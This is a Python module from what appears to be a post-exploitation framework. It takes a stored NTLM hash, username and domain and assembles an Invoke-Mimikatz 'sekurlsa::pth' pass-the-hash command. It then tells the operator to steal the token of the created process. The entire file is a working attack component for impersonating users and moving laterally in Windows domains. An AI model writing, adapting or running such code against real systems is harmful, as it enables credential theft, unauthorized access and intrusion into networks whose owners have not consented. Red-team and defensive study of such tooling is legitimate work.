import logging

from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult

log = logging.getLogger(__name__)


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = dict(context.params)
        # if a credential ID is specified, try to parse
        cred_id = params["CredID"]
        if cred_id != "":
            with SessionLocal() as db:
                cred = context.main_menu.credentialsv2.get_by_id(db, cred_id)

                if not cred:
                    raise ModuleValidationException("CredID is invalid!")

                if cred.credtype != "hash":
                    raise ModuleValidationException("An NTLM hash must be used!")

                if cred.username != "":
                    params["user"] = cred.username
                if cred.domain != "":
                    params["domain"] = cred.domain
                if cred.password != "":
                    params["ntlm"] = cred.password

        if params["ntlm"] == "":
            log.error("ntlm hash not specified")

        # build the custom command with whatever options we want
        command = "sekurlsa::pth /user:" + params["user"]
        command += " /domain:" + params["domain"]
        command += " /ntlm:" + params["ntlm"]

        # base64 encode the command to pass to Invoke-Mimikatz
        script_end = "Invoke-Mimikatz -Command '\"" + command + "\"'"

        script_end += (
            ';"`nUse credentials/token to steal the token of the created PID."'
        )

        return context.finish(script_end)
